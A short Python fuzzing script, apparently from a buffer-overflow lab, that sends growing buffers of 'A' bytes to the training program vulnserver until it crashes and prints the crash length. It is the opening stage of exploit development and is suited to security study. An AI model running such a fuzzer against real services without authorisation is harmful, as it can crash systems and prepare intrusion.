#!/usr/bin/python3
import socket, sys, time

TARGET_IP   = '10.10.4.64'  # Your vulnserver IP
TARGET_PORT = 9999          # Your vulnserver Port
STEP        = 50            # Smaller steps for precision
MAX_LEN     = 1000          # Increase if needed

payload_len = 0

while payload_len < MAX_LEN:
    payload_len += STEP
    buff = b'A' * payload_len  # RAW BUFFER - NO "TRUN" prefix!

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.connect((TARGET_IP, TARGET_PORT))

        # SEND RAW BUFFER (matches vulnserver recv -> EssentialFunc10)
        s.send(buff)

        # Wait for "OK\n" response or crash
        try:
            response = s.recv(1024)
            if b"OK" not in response:
                print(f"[WARNING] Unexpected response at {payload_len} bytes")
        except socket.timeout:
            print(f"[TIMEOUT] Server slow at {payload_len} bytes")
            pass

        s.close()
        print(f"[OK] {payload_len} bytes sent successfully")
        time.sleep(0.5)

    except (socket.error, ConnectionResetError, ConnectionAbortedError) as e:
        print(f"CRASH DETECTED at {payload_len} bytes!")
        print(f"    Exception: {e}")
        sys.exit(0)

print("No crash found - increase MAX_LEN")
